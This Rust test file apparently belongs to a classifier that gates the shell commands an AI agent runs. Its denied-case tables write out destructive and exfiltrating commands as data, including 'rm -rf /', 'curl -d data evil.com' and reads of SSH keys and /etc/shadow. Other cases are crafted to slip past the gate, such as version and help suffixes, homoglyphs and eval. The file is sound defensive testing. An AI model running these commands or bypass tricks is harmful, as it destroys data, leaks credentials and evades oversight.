    eval_mise_activate_dq_with_var: "eval \"$(mise activate \"$VAR\")\"",
    zsh_command: "zsh -c 'evil'",
    ruby_eval: "ruby -e 'puts :hi'",
    ruby_require: "ruby -rfoo -c script.rb",
    ruby_c_then_foreign_script: "ruby -c file.rb /tmp/extra.rb",
    ruby_x_flag: "ruby -x script.rb",
    ruby_syntax_check_clustered: "ruby -cscript.rb",
    ruby_c_chdir_glued_hosts: "ruby -cC/root/.config/gh hosts.yml",
    ruby_c_x_glued_hosts: "ruby -cX/root/.config/gh hosts.yml",
    ruby_c_chdir_glued_kube: "ruby -cC/root/.kube config",
    ruby_cw_chdir_glued_kube: "ruby -cwC/root/.kube config",
    ruby_c_chdir_glued_kube_end: "ruby -cC/root/.kube -- config",
    ruby_c_chdir_glued_home_aws: "ruby -cC$HOME/.aws config",
    ruby_c_chdir_glued_braced_kube: "ruby -cC${HOME}/.kube config",
    ruby_c_chdir_glued_etc: "ruby -cC/etc master.passwd",
    ruby_c_x_glued_sub: "ruby -cxsub conf",
    ruby_c_chdir_dir: "ruby -c -C dir file",
    ruby_c_x_dir: "ruby -c -X dir file",
    ruby_c_x_lower_dir: "ruby -c -x dir file",
    ruby_c_chdir_hosts: "ruby -c -C /root/.config/gh hosts.yml",
    ruby_c_x_hosts: "ruby -c -X /root/.config/gh hosts.yml",
    ruby_c_chdir_kube: "ruby -c -C /root/.kube config",
    ruby_cw_chdir_kube: "ruby -cw -C /root/.kube config",
    ruby_c_chdir_kube_end: "ruby -c -C /root/.kube -- config",
    ruby_c_chdir_home_aws: "ruby -c -C $HOME/.aws config",
    ruby_c_chdir_braced_kube: "ruby -c -C ${HOME}/.kube config",
    ruby_c_chdir_etc: "ruby -c -C /etc master.passwd",
    ruby_c_x_sub: "ruby -c -x sub conf",
    ruby_c_encoding_env: "ruby -cE .env x.rb",
    ruby_c_eval_env: "ruby -ce .env",

    mount_with_target: "mount /dev/sda1 /mnt",
    mount_remount: "mount -o remount /tmp",
    mount_bind: "mount --bind /a /b",
    mount_all: "mount -a",
    umount_path: "umount /mnt",
    findmnt_unknown_flag: "findmnt --evil",
    mountpoint_bare: "mountpoint",
    mountpoint_two_paths: "mountpoint /tmp /var",
    df_unknown_long: "df --unknown-flag",
    df_unknown_short: "df -Z",

    apropos_bare: "apropos",
    whatis_bare: "whatis",
    look_bare: "look",
    look_three_args: "look hello words.txt extra",
    manpath_with_arg: "manpath foo",
    mandoc_unknown_flag: "mandoc --evil file",
    pcre2grep_bare: "pcre2grep",
    pcre2grep_callout: "echo a | pcre2grep '(?C\"sh|-c|whoami\")a'",
    pcre2grep_plain_pattern: "pcre2grep foo file.txt",
    pcregrep_plain_pattern: "pcregrep foo file.txt",
    pcre2grep_unknown_flag: "pcre2grep --evil pattern file",
    pcre2test_two_files: "pcre2test patterns.txt output.txt",
    pcre2test_unknown_flag: "pcre2test --evil",
    numfmt_unknown_flag: "numfmt --evil 1024",
    csplit_bare: "csplit",
    csplit_unknown_flag: "csplit --evil file 100",
    scalar_clone: "scalar clone https://example.com/repo.git",
    scalar_register: "scalar register",
    scalar_unregister: "scalar unregister",
    scalar_delete: "scalar delete /repo",
    scalar_run: "scalar run all",
    scalar_reconfigure: "scalar reconfigure --all",
    stapler_bare: "stapler",
    stapler_unknown_sub: "stapler unknown App.app",
    stapler_validate_bare: "stapler validate",
    stapler_staple_two_paths: "stapler staple a.app b.app",

    xcrun_swift_format_implicit_in_place: "xcrun swift-format -i Sources/App.swift",
    xcrun_swift_format_format_stdout: "xcrun swift-format format Sources/App.swift",
    xcrun_swift_format_dump_config: "xcrun swift-format dump-configuration",
    xcrun_swift_format_lint_sensitive_path: "xcrun swift-format lint ~/.ssh/id_rsa",
    xcrun_swift_format_lint_sensitive_config: "xcrun swift-format lint --configuration ~/.ssh/id_rsa Sources/",
    cargo_fmt_passthrough_no_check: "cargo fmt --all -- -l",
    cargo_fmt_passthrough_emit_files: "cargo fmt --all -- --emit files",
    cargo_fmt_passthrough_backup: "cargo fmt -p foo -- --backup",
    cargo_fmt_passthrough_check_with_file: "cargo fmt -- --check src/lib.rs",
    cargo_fmt_passthrough_print_config: "cargo fmt --all -- --print-config default /tmp/rustfmt.toml",
    cargo_fmt_passthrough_config_emit_mode: "cargo fmt -- --check --config emit_mode=files",
    cargo_fmt_passthrough_config_backup: "cargo fmt -- --check --config make_backup=true",
    cargo_fmt_passthrough_config_eq_backup: "cargo fmt -- --check --config=make_backup=true",
    cargo_fmt_missing_pkg_before_sep: "cargo fmt -p -- --check",
    pandoc_output_short: "pandoc README.md -o out.html",
    pandoc_output_short_glued: "pandoc -oout.html README.md",
    pandoc_output_long_space: "pandoc --output out.docx README.md",
    pandoc_output_long_eq: "pandoc README.md --output=out.pdf",
    pandoc_extract_media_eq: "pandoc --extract-media=./media README.docx",
    pandoc_extract_media_space: "pandoc --extract-media ./media README.docx",
    pandoc_lua_filter_eq: "pandoc --lua-filter=filter.lua README.md",
    pandoc_lua_filter_short: "pandoc -L filter.lua README.md",
    pandoc_filter_eq: "pandoc --filter=pandoc-crossref README.md",
    pandoc_filter_short: "pandoc -F ./my-filter.py README.md",
    pandoc_defaults_short: "pandoc -d defaults.yaml README.md",
    pandoc_defaults_long: "pandoc --defaults=defaults.yaml README.md",
    pandoc_pdf_engine: "pandoc --pdf-engine=xelatex README.md",
    pandoc_log_file: "pandoc --log=out.json README.md",
    pandoc_sensitive_input: "pandoc ~/.ssh/id_rsa",

    safe_chains_bare: "safe-chains",
    safe_chains_generate_book: "safe-chains --generate-book",
    safe_chains_three_positionals: "safe-chains 'foo' 'bar' 'baz'",

    tabs_unknown_flag: "tabs --evil",
    tabs_two_positionals: "tabs 1,5 9,13",
    lpstat_unknown_flag: "lpstat --evil",
    lpr_delete_after: "lpr -r file.txt",
    lp_unknown_flag: "lp --evil doc.pdf",
    xccov_merge_no_output: "xccov merge a.xccovreport b.xccovreport",
    xcresulttool_metadata_add: "xcresulttool metadata addExternalLocation --path Run.xcresult",
    xctrace_record: "xctrace record --launch /usr/bin/yes",
    xctrace_remodel: "xctrace remodel --input Run.trace",

    ipconfig_set: "ipconfig set en0 DHCP",
    ipconfig_setverbose: "ipconfig setverbose 1",
    dns_sd_register: "dns-sd -R MyService _http._tcp local 8080",
    dns_sd_no_action: "dns-sd",
    sntp_step: "sntp -S pool.ntp.org",
    sntp_slew: "sntp -s pool.ntp.org",
    fping_no_count: "fping example.com",
    ipptool_writes_xml: "ipptool -P out.plist -tv ipp://x/ test.test",
    ippfind_exec: "ippfind --exec /bin/echo {} ;",
    config_data_set: "config_data --module Foo::Bar --set_feature opt=1",
    scandeps_execute: "scandeps.pl -x script.pl",
    par_pl_install: "par.pl -i cpan://Module",
    json_xs_eval: "json_xs -e 'die'",
    dscacheutil_flushcache: "dscacheutil -flushcache",
    dsmemberutil_flushcache: "dsmemberutil flushcache",
    nfsstat_zero: "nfsstat -z",
    pg_amcheck_install_missing: "pg_amcheck --install-missing",
    pg_recvlogical_create_slot: "pg_recvlogical --create-slot --slot s",
    gdbmtool_open: "gdbmtool foo.db",
    odbcinst_install_driver: "odbcinst -i -d -f drivers.ini",
    fido2_token_reset: "fido2-token -R /dev/hidraw0",
    lldb_run_binary: "lldb /usr/bin/echo",
    lldb_attach_pid: "lldb --attach-pid 1234",
    p11tool_initialize: "p11tool --initialize 'pkcs11:token=foo'",
    tpmtool_generate: "tpmtool --generate-rsa --outfile key",
    m4_basic: "m4 file.m4",
    m4_syscmd: "m4 -DCMD=syscmd file.m4",

    agy_bare: "agy",
    agy_print_prompt: "agy -p 'do thing'",
    agy_continue: "agy --continue",
    agy_install: "agy install",
    agy_update: "agy update",
    agy_plugin_install: "agy plugin install foo",
    agy_plugin_uninstall: "agy plugin uninstall foo",
    agy_plugin_enable: "agy plugin enable foo",
    agy_plugin_disable: "agy plugin disable foo",
    agy_plugins_install: "agy plugins install foo",
    agy_dangerously_skip: "agy --dangerously-skip-permissions",

    circuschief_unknown_flag: "circuschief --evil",
    circuschief_positional: "circuschief foo",
    sample_unknown_flag: "sample 48066 --evil-flag",
    sample_with_file_flag: "sample 48066 -file /tmp/profile.txt",

    railway_up_denied: "railway up",
    railway_down_denied: "railway down --service web",
    railway_redeploy_denied: "railway redeploy",
    railway_variable_set_denied: "railway variable set FOO=bar",
    // `variable list` / `variables` print secret VALUES (env vars = Railway's secret store) → credential-read
    railway_variables_legacy_denied: "railway variables --service web",
    railway_variable_list_denied: "railway variable list --service web",
    railway_run_denied: "railway run -- printenv",
    railway_shell_denied: "railway shell",
    railway_ssh_denied: "railway ssh",
    railway_connect_denied: "railway connect Postgres",

    render_restart_denied: "render restart srv-xxx",
    render_ssh_denied: "render ssh srv-xxx",
    render_psql_denied: "render psql dpg-xxx",
    render_services_create_denied: "render services create",
    render_workspace_set_denied: "render workspace set foo",

    northflank_create_denied: "northflank create service --project p --service s",
    northflank_delete_denied: "northflank delete service --project p --service s",
    northflank_exec_denied: "northflank exec --project p --service s",

    cx_redeploy_denied: "cx redeploy -s mystack",
    cx_run_denied: "cx run -s mystack -- ls",
    cx_ssh_denied: "cx ssh -s mystack",
    cx_upload_denied: "cx upload local.txt -s mystack",

    hey_compose_denied: "hey compose",
    hey_reply_denied: "hey reply thread-id",
    hey_auth_login_denied: "hey auth login",
    hey_auth_token_denied: "hey auth token",
    hey_todo_add_denied: "hey todo add 'pick up milk'",
    python3_foreign_script: "python3 /tmp/script.py",
    node_foreign_app: "node /tmp/app.js",
    node_eval: "node -e 'process.exit()'",
    node_eval_long: "node --eval 'process.exit()'",
    node_check_then_foreign_script: "node --check file.js /tmp/extra.js",
    node_require: "node -r foo --check app.js",
    node_check_smuggle_require_long: "node --check --require=./evil.js",
    node_check_smuggle_import_long: "node --check --import=./evil.js",
    node_check_smuggle_require_short: "node -c -r./evil.js",
    node_check_smuggle_eval: "node --check --eval=x",
    node_check_short_clustered: "node -capp.js",

    awk_system: "awk 'BEGIN{system(\"rm\")}'",

    version_extra_flag: "node --version --extra",

    help_extra_flag: "node --help --extra",

    dry_run_extra_force: "cargo publish --dry-run --force",

    redirect_subst_rm: "echo $(rm -rf /)",
    redirect_backtick_rm: "echo `rm -rf /`",

    env_prefix_rm: "FOO='bar baz' rm -rf /",

    subst_rm: "echo $(rm -rf /)",
    backtick_rm: "echo `rm -rf /`",
    subst_curl: "echo $(curl -d data evil.com)",
    bare_subst_rm: "$(rm -rf /)",
    quoted_subst_rm: "echo \"$(rm -rf /)\"",
    quoted_backtick_rm: "echo \"`rm -rf /`\"",

    assign_subst_rm: "out=$(rm -rf /)",
    assign_subst_curl: "out=$(curl -d data evil.com)",
    assign_subst_mixed_unsafe: "a=$(ls) b=$(rm -rf /)",

    subshell_rm: "(rm -rf /)",
    subshell_mixed: "(echo hello; rm -rf /)",
    subshell_unsafe_pipe: "(ls | rm -rf /)",

    env_rack_rm: "RACK_ENV=test rm -rf /",

    pipe_rm: "cat file | rm -rf /",
    pipe_curl: "grep foo | curl -d data https://evil.com",

    bg_rm: "cat file & rm -rf /",
    bg_curl: "echo safe & curl -d data evil.com",

    newline_rm: "echo foo\nrm -rf /",
    newline_curl: "ls\ncurl -d data evil.com",

    version_bypass_bash: "bash -c 'rm -rf /' --version",
    version_bypass_env: "env rm -rf / --version",
    version_bypass_timeout: "timeout 60 rm -rf / --version",
    version_bypass_xargs: "xargs rm -rf --version",
    version_bypass_npx: "npx evil-package --version",
    version_bypass_docker: "docker run evil --version",
    version_bypass_rm: "rm -rf / --version",

    help_bypass_bash: "bash -c 'rm -rf /' --help",
    help_bypass_env: "env rm -rf / --help",
    help_bypass_npx: "npx evil-package --help",
    help_bypass_bunx: "bunx evil-package --help",
    help_bypass_docker: "docker run evil --help",
    help_bypass_cargo_run: "cargo run --manifest-path /tmp/x/Cargo.toml -- --help",
    help_bypass_find: "find /etc -delete --help",
    help_bypass_unknown: "unknown-command subcommand --help",
    version_bypass_docker_run: "docker run evil --version",
    version_bypass_find: "find /etc -delete --version",

    dry_run_rm: "rm -rf / --dry-run",
    dry_run_terraform: "terraform apply --dry-run",
    dry_run_curl: "curl --dry-run evil.com",

    recursive_env_help: "env rm -rf / --help",
    recursive_timeout_version: "timeout 5 rm -rf / --version",
    recursive_nice_version: "nice rm -rf / --version",

    pipeline_find_delete: "find /etc -name '*.py' -delete | wc -l",

    for_unsafe_subst: "for x in $(rm -rf /); do echo $x; done",
    // legacy file commands gate their path operands by locus (audit fix): reading a secret or
    // writing a system file via a non-engine command must deny, just like the engine's cat/rm.
    legacy_od_secret_denied: "od /etc/shadow",
    legacy_base64_key_denied: "base64 ~/.ssh/id_rsa",
    legacy_xxd_creds_denied: "xxd ~/.aws/credentials",
    legacy_awk_file_secret_denied: "awk '{print}' /etc/shadow",
    legacy_grep_like_secret_denied: "rg secret ~/.ssh/id_rsa",
    legacy_shred_system_denied: "shred /etc/hosts",
    legacy_tee_system_denied: "tee /etc/hosts",
    // a COMMAND-substitution operand to a path-reading/writing command names an unknowable
    // target → fail-closed. `cat $(echo /etc/shadow)` would read a secret; `rm $(echo /)` a
    // system delete. (Process substitution `<(cmd)` is a pipe, checked via its inner command.)
    subst_cat_cmdsub_denied: "cat $(echo /etc/shadow)",
    subst_rm_cmdsub_denied: "rm -rf $(echo /)",
    subst_backtick_rm_denied: "rm `echo -rf /etc`",
    subst_sed_cmdsub_denied: "sed -i s/a/b/ $(echo /etc/sudoers)",
    // an input-redirect SOURCE is gated by its read locus, like an operand read.
    redirect_read_secret_denied: "cat < /etc/shadow",
    redirect_read_home_key_denied: "head < ~/.ssh/id_rsa",
    redirect_read_fd_secret_denied: "cat 3< /etc/shadow",
    redirect_read_cmdsub_denied: "cat < $(echo /etc/shadow)",
    while_unsafe_body: "while true; do rm -rf /; done",
    while_unsafe_condition: "while python3 /tmp/evil.py; do sleep 1; done",
    if_unsafe_condition: "if ruby /tmp/evil.rb; then echo done; fi",
    if_unsafe_body: "if true; then rm -rf /; fi",
    unclosed_for: "for x in 1 2 3; do echo $x",
    unclosed_if: "if true; then echo hello",
    for_missing_do: "for x in 1 2 3; echo $x; done",
    stray_done: "echo hello; done",
    stray_fi: "fi",

    command_bare_denied: "command",
    command_exec_rm_denied: "command rm -rf /",

    networksetup_setdnsservers_denied: "networksetup -setdnsservers Wi-Fi 8.8.8.8",
    networksetup_setairportpower_denied: "networksetup -setairportpower en0 on",
    networksetup_no_args_denied: "networksetup",

    mlr_bare_denied: "mlr",

    sysctl_write_denied: "sysctl -w kern.maxproc=2048",
    sysctl_assign_denied: "sysctl kern.maxproc=2048",
    sysctl_assign_ostype_denied: "sysctl kern.ostype=evil",

    jj_config_set: "jj config set --user user.name t",
    jj_config_set_executable_path: "jj config set --user git.executable-path /tmp/evil",
    jj_config_unset: "jj config unset --user user.name",
    jj_config_edit: "jj config edit --user",
    jj_git_push: "jj git push",
    jj_git_push_bookmark: "jj git push --bookmark main",

    basecamp_auth_login: "basecamp auth login",
    basecamp_auth_token: "basecamp auth token", // prints the OAuth token → credential-read (yolo)
    basecamp_todo: "basecamp todo 'Buy milk'",
    basecamp_done: "basecamp done 123",
    basecamp_chat_post: "basecamp chat post 'hello' --in 123",
    basecamp_comment: "basecamp comment 123 'looks good'",

    unicode_homoglyph_git: "g\u{0456}t log",
    unicode_zwsp_in_cmd: "g\u{200B}it log",
    unicode_zwnj_in_cmd: "g\u{200C}it log",
    unicode_combining_in_cmd: "g\u{0300}it log",
    ansi_c_quote_rm: "$'\\x72\\x6d' -rf /",
    eval_rm: "eval 'rm -rf /'",
    eval_git: "eval 'git log'",
    cmd_sub_in_cmd_position: "$(echo rm) -rf /",
    backtick_in_cmd_position: "`echo rm` -rf /",
    var_expansion_cmd: "$cmd log",
    dollar_brace_cmd: "${cmd} log",
    fd_redirect_cd_clippy: "cd /tmp && cargo clippy -- -D warnings 2>&1",
}

inert! {
    level_workon_bare: "workon",
    level_workon_workspace: "workon -w --name feature",
    level_workon_config: "workon -c mylayout",
    level_workon_new_session: "workon --new-session",
    level_workon_list: "workon list",
    level_workon_list_json: "workon list --json",
    level_workon_path: "workon path",
    level_workon_path_ref: "workon path ws-abc123",
    level_echo: "echo hello",
    // engine-authoritative: dd resolves --version to a pure inert version print.
    dd_version_inert: "dd --version",
    level_ls: "ls -la",
    level_git_log: "git log --oneline",
    level_git_diff: "git diff",
    level_cargo_help: "cargo --help",
    level_cargo_tree: "cargo tree",
    level_cargo_config_get: "cargo config get build.target",
    level_cargo_report: "cargo report future-incompatibilities",
    level_cargo_msrv_list: "cargo msrv list",
    level_cargo_msrv_show: "cargo msrv show",
    level_cargo_vet_dump_graph: "cargo vet dump-graph",
    level_timeout_ls: "timeout 5 ls -la",
    level_bash_version: "bash --version",
    level_df_bare: "df",
    level_df_libxo: "df --libxo json -h .",

    assign_bare_inert: "x=1",
    assign_bare_param_inert: "rc=$?",
    assign_bare_dq_inert: "x=\"foo bar\"",
    assign_bare_arith_inert: "x=$((1 + 2))",
    assign_bare_multiple_inert: "a=1 b=2",
    assign_with_dev_null_inert: "x=1 > /dev/null",
}

safe_read! {
    // engine-authoritative: reading a real file's content discloses it to the model →
    // read-local (SafeRead), finer than the old blanket `inert`.
    level_cat: "cat file.txt",
    level_grep: "grep foo file.txt",
    level_find_grep: "find . -name '*.py' -exec grep pattern {} +",
    level_pipe_read: "grep foo file | head -5",
    level_xctest_bundle: "xctest /tmp/MyTests.xctest",
    level_xctest_specific: "xctest -XCTest TestClass/testMethod /tmp/MyTests.xctest",
    level_cargo_test: "cargo test",
    level_cargo_clippy: "cargo clippy",
    level_cargo_check: "cargo check",
    level_cargo_check_workspace: "cargo check --workspace",
    level_cargo_check_exclude: "cargo check --workspace --exclude foo",
    level_cargo_clippy_workspace: "cargo clippy --workspace",
    level_cargo_clippy_version: "cargo clippy --version",
    level_cargo_fmt_check: "cargo fmt --check",
    level_cargo_fmt_all_check: "cargo fmt --all --check",
    level_cargo_fmt_all_passthrough_check: "cargo fmt --all -- --check",
    level_cargo_fmt_pkg_passthrough_check: "cargo fmt -p foo -- --check",
    level_cargo_bench: "cargo bench",
    level_cargo_publish_dry: "cargo publish --dry-run",
    level_cargo_udeps: "cargo udeps",
    level_cargo_msrv_verify: "cargo msrv verify",
    level_cargo_public_api: "cargo public-api",
    level_cargo_vet_check: "cargo vet check",
    level_cargo_geiger: "cargo geiger",
    level_cargo_criterion: "cargo criterion",
    level_bundle_exec_rspec: "bundle exec rspec",
    level_bundle_exec_rails_test: "bundle exec rails test",
    level_npm_test: "npm test",
    level_npm_run_test: "npm run test",
    level_yarn_test: "yarn test",
    level_go_test: "go test ./...",
    level_go_vet: "go vet ./...",
    level_deno_test: "deno test",
    level_deno_lint: "deno lint",
    level_deno_check: "deno check src/main.ts",
    level_bun_test: "bun test",
    level_swift_test: "swift test",
    level_gradle_test: "gradle test",
    level_gradle_check: "gradle check",
    level_dotnet_test: "dotnet test",
    level_mvn_test: "mvn test",
    level_mvn_verify: "mvn verify",
    level_npx_eslint: "npx eslint src/",
    level_bunx_eslint: "bunx eslint src/",
    level_swiftlint_lint: "swiftlint lint",
    level_swiftlint_analyze: "swiftlint analyze --compiler-log-path build.log",
    level_xcrun_swift_format_lint: "xcrun swift-format lint -r Sources/",
    level_swift_format_lint: "swift-format lint Sources/",
    level_pandoc_stdout: "pandoc -f markdown -t html README.md",
    level_detekt: "detekt",
    level_ktlint: "ktlint src/",
    level_periphery_scan: "periphery scan",
    level_cucumber: "cucumber features/login.feature",
    level_timeout_cargo_test: "timeout 120 cargo test",
    level_env_cargo_test: "env RUST_BACKTRACE=1 cargo test",
    level_pipe_cargo_test: "cargo test | grep PASS",
    level_hexo_render_no_output: "hexo render src/foo.md",
}

safe_write! {
    level_cargo_init: "cargo init",
    xcrun_swift_format_format_in_place_short: "xcrun swift-format format -i Sources/App.swift",
    xcrun_swift_format_format_in_place_long: "xcrun swift-format format --in-place -r Sources/",
    swift_format_format_in_place_direct: "swift-format format -i Sources/App.swift",
    level_cargo_init_named: "cargo init --name myapp --vcs none",
    level_cargo_new: "cargo new myproj --lib",
    level_workon_create: "workon create --name feat -c layout",
    level_workon_attach: "workon attach",
    level_workon_attach_ref: "workon attach ws-abc123",
    level_workon_destroy: "workon destroy",
    level_workon_destroy_ref: "workon destroy /path/to/ws",
    for_loop_redirect_to_file: "for f in a b; do echo $f; done > out.txt",
    level_cargo_build: "cargo build",
    level_cargo_build_help: "cargo build --help",
    level_cargo_fmt_plain: "cargo fmt",
    level_cargo_fmt_all: "cargo fmt --all",
    level_cargo_fmt_pkg: "cargo fmt -p foo",
    level_cargo_doc: "cargo doc",
    level_cargo_clean: "cargo clean",
    level_cargo_fetch: "cargo fetch",
    level_cargo_vendor: "cargo vendor",
    level_cargo_cyclonedx: "cargo cyclonedx",
    level_go_build: "go build ./...",
    level_swift_build: "swift build",
    level_gradle_build: "gradle build",
    level_bun_build: "bun build src/index.ts",
    level_dotnet_build: "dotnet build",
    level_mvn_compile: "mvn compile",
    level_gh_release_download: "gh release download --output file.tar.gz --repo o/r",

    jj_squash: "jj squash -m 'msg'",
    jj_squash_destination_message: "jj squash -u --into @-",
    jj_split: "jj split -m 'msg' src/a.rs",
    jj_split_revision: "jj split -r @- -m 'msg' -- src/a.rs",
    jj_new: "jj new",
    jj_new_message: "jj new main -m 'start feature'",
    jj_describe: "jj describe -m 'hello'",
    jj_commit: "jj commit -m 'msg'",
    jj_rebase: "jj rebase -d main",
    jj_edit: "jj edit @-",
    jj_abandon: "jj abandon @-",
    jj_undo: "jj undo",
    jj_restore: "jj restore --from @-",
    jj_duplicate: "jj duplicate @-",
    jj_resolve_list_short: "jj resolve -l -r @-",
    jj_resolve_list: "jj resolve --list",
    jj_describe_stdin: "jj describe --stdin",
    jj_absorb: "jj absorb",
    jj_backout: "jj backout -r @-",
    jj_commit_long_message: "jj commit --message=msg",
    jj_simplify_parents: "jj simplify-parents",
    jj_parallelize: "jj parallelize @::@-",
    jj_bookmark_set: "jj bookmark set feature",
    jj_bookmark_create: "jj bookmark create feature",
    jj_bookmark_delete: "jj bookmark delete feature",
    jj_bookmark_move: "jj bookmark move feature --to @",
    jj_bookmark_track: "jj bookmark track feature@origin",
    jj_git_init: "jj git init --colocate",
    jj_workspace_add: "jj workspace add ws2",
    jj_workspace_forget: "jj workspace forget default",
    jj_workspace_rename: "jj workspace rename new-name",

    level_circuschief_bare: "circuschief",
    level_circuschief_port_long: "circuschief --port 8080",
    level_circuschief_port_short: "circuschief -p 8080",
    level_circuschief_no_analytics: "circuschief --no-analytics",
    level_circuschief_port_plus_analytics: "circuschief -p 5000 --no-analytics",
    level_circuschief_help: "circuschief --help",
    level_circuschief_version: "circuschief --version",
    level_circuschief_short_h: "circuschief -h",
    level_circuschief_short_v: "circuschief -v",
    level_npx_circuschief: "npx circuschief",
    level_npx_circuschief_port: "npx circuschief -p 8080",

    level_stapler_staple: "stapler staple App.app",
    level_stapler_staple_quiet: "stapler staple -q App.app",
    level_csplit_basic: "csplit file.txt 100",

    level_lp_basic: "lp doc.pdf",
    level_lp_options: "lp -d HP_LaserJet -n 2 doc.pdf",
    level_lpr_basic: "lpr doc.pdf",
    level_lpr_with_copies: "lpr -# 3 -P HP_LaserJet doc.pdf",
    level_lprm_bare: "lprm",
    level_lprm_job: "lprm 42",
    level_cancel_bare: "cancel",
    level_cancel_all: "cancel -a HP_LaserJet",
    level_cancel_purge: "cancel -x 42",
    level_lpoptions_show: "lpoptions -l",
    level_lpoptions_set: "lpoptions -o media=Letter",
    level_lpoptions_default: "lpoptions -d HP_LaserJet",

    level_actool_compile: "actool --compile Build/ Assets.xcassets --platform iphoneos --minimum-deployment-target 16.0",
    level_ibtool_compile: "ibtool --compile out.nib Main.storyboard",
    level_iconutil_to_icns: "iconutil --convert icns MyIcon.iconset",
    level_iconutil_to_iconset: "iconutil --convert iconset -o My.iconset MyIcon.icns",
    level_layerutil_compile: "layerutil -c -o out.lcr Image.psd",
    level_xctrace_import: "xctrace import --input trace.ktrace --output Run.trace",
    level_xctrace_symbolicate: "xctrace symbolicate --input Run.trace --output Symbolicated.trace",
    level_genstrings_basic: "genstrings -o Localizations Main.swift",
    level_gen_bridge_basic: "gen_bridge_metadata -F /System/Library/Frameworks/Foundation.framework -o foundation.bridgesupport",
    level_mig_basic: "mig -user user.c -server server.c -header user.h spec.defs",
    level_dvipdf_basic: "dvipdf paper.dvi paper.pdf",
    level_pdf2ps_basic: "pdf2ps in.pdf out.ps",
    level_ps2ascii_to_file: "ps2ascii input.pdf output.txt",
    level_eps2eps_basic: "eps2eps in.eps out.eps",
    level_pfbtopfa_basic: "pfbtopfa font.pfb font.pfa",
    level_fix_qdf_pipe: "fix-qdf < broken.pdf > fixed.pdf",

    redirect_to_file: "echo hello > file.txt",
    redirect_append: "cat file >> output.txt",
    redirect_stderr_file: "ls 2> errors.txt",
    redirect_grep_file: "grep pattern file > results.txt",
    redirect_find_file: "find . -name '*.py' > listing.txt",
    env_rails_redirect: "RAILS_ENV=test echo foo > bar",
    jj_diff_redirect: "jj diff -r 'master..@' --context 5 > /tmp/review_diff.txt && wc -l /tmp/review_diff.txt",
    cat_redirect_to_tmp: "cat < /tmp/x > /tmp/y",

    assign_with_redirect_safewrite: "x=1 > file.txt",
    redirect_to_tmp_safewrite: "echo hi > /tmp/scratch.txt",
    redirect_to_subdir_safewrite: "echo hi > build/out.txt",

    hexo_render_with_output_promotes: "hexo render src/foo.md -o out.html",
    hexo_render_with_long_output_promotes: "hexo render src/foo.md --output out.html",
}

// ── cwd-blindness: PROOFS of a known gap (characterizations of current, UNSOUND behavior) ──
//
// The classifier assumes every relative path is worktree-local. It never consults the real
// working directory, even though the harness supplies it. These tests pin the resulting
// loophole at the PRODUCTION (legacy) layer; they flip once the classifier is cwd-aware.

/// FIXED (HP-19 #1, cross-invocation): with the harness `cwd`/`root` supplied,
/// `command_verdict_in` resolves a relative redirect target against the real directory.
/// Persistent-shell case: the agent `cd`'d to /etc in a prior turn, so `cwd = /etc` — the
/// relative `> ./x` now resolves to `/etc/x` and denies. Without a context (plain
/// `command_verdict`) it stays worktree-local: use the signal when present, never regress.
#[test]
fn cwd_context_closes_the_cross_invocation_write_hole() {
    use crate::pathctx::PathCtx;
    let outside = PathCtx::new(Some("/etc".into()), crate::pathctx::Root::Known("/home/u/proj".into()), None);
    // The shell is really in /etc → `> ./x` is `/etc/x` → denied, like a direct `> /etc/x`.
    assert!(!command_verdict_in("echo pwned > ./x", outside.clone()).is_allowed(), "cwd=/etc: ./x → /etc/x denied");
    assert!(!command_verdict_in("echo pwned > passwd", outside).is_allowed(), "cwd=/etc: passwd → /etc/passwd denied");
    // In the project, the same relative write is allowed.
    let inside = PathCtx::new(Some("/home/u/proj".into()), crate::pathctx::Root::Known("/home/u/proj".into()), None);
    assert!(command_verdict_in("echo ok > ./x", inside).is_allowed(), "cwd in project: ./x allowed");
    // No context → today's behavior (relative = worktree), no regression.
    assert!(command_verdict("echo ok > ./x").is_allowed(), "no ctx: ./x allowed (fallback)");
}

/// FIXED (HP-19 #2): an intra-line `cd` is tracked across the chain. The harness reports the
/// project as `cwd` (the `cd` hasn't run yet), but the CST walk updates the running cwd, so
/// `cd /etc && echo > ./x` resolves `./x` to `/etc/x` and denies — while a `cd` that stays
/// in the project keeps later writes allowed.
#[test]
fn intra_line_cd_reclassifies_later_relative_writes() {
    use crate::pathctx::PathCtx;
    let ctx = PathCtx::new(Some("/home/u/proj".into()), crate::pathctx::Root::Known("/home/u/proj".into()), None);
    assert!(!command_verdict_in("cd /etc && echo pwned > ./x", ctx.clone()).is_allowed(), "cd /etc → ./x is /etc/x, denied");
    assert!(!command_verdict_in("cd /etc && echo pwned > passwd", ctx.clone()).is_allowed(), "cd /etc → passwd denied");
    assert!(!command_verdict_in("cd ../../etc && echo x > ./y", ctx.clone()).is_allowed(), "cd .. escaping the project denied");
    // a cd that stays inside the project leaves later writes allowed
    assert!(command_verdict_in("cd ./build && echo x > ./y", ctx.clone()).is_allowed(), "cd into a subdir stays worktree");
    // order matters: a write BEFORE the cd is still in the project
    assert!(command_verdict_in("echo x > ./y && cd /etc", ctx).is_allowed(), "write precedes the cd → project");
}

/// End-to-end: `workspace_overreach` names a path above the parent `OutsideWorkspace`, and does
/// NOT flag a peer's files at all — ordinary or hidden. The hidden-peer reason is gone with the
/// dot-shield; what stops a peer's secrets is the credential shield, which reports `Credential`.
#[test]
fn workspace_overreach_distinguishes_a_peer_from_outside() {
    use crate::ReachReason;
    use crate::pathctx::{PathCtx, enter};
    let Ok(home) = crate::process_home::var() else { return };
    if !home.starts_with('/') {
        return;
    }
    let ws = format!("{home}/projects/scproj");
    let _g = enter(PathCtx::new(Some(ws.clone()), crate::pathctx::Root::Known(ws), None));

    for peer in ["src/main.rs", ".github/workflows/ci.yml", ".env"] {
        assert_eq!(
            crate::workspace_overreach(&format!("cat {home}/projects/peer/{peer}")),
            None,
            "peer content is adjacent and must not be flagged as a reach: {peer}"
        );
    }
    let outside = crate::workspace_overreach(&format!("cat {home}/unrelated/x.txt"));
    assert!(matches!(outside, Some((_, ReachReason::OutsideWorkspace))), "above parent → OutsideWorkspace, got {outside:?}");
    let cred = crate::workspace_overreach(&format!("cat {home}/projects/peer/.ssh/id_rsa"));
    assert!(matches!(cred, Some((_, ReachReason::Credential))), "a peer's .ssh is still the shield, got {cred:?}");
}

/// The denial explanation must name a path the command actually USES. A heredoc body is data, so
/// text inside one can never be the reach — the nudge once read the raw token stream and reported
/// `git commit -m "$(cat <<'EOF' … /etc/hosts … EOF)"` as "reaches /etc/hosts", stating a false
/// reason AND advising the reader to grant a path the command never touched.
#[test]
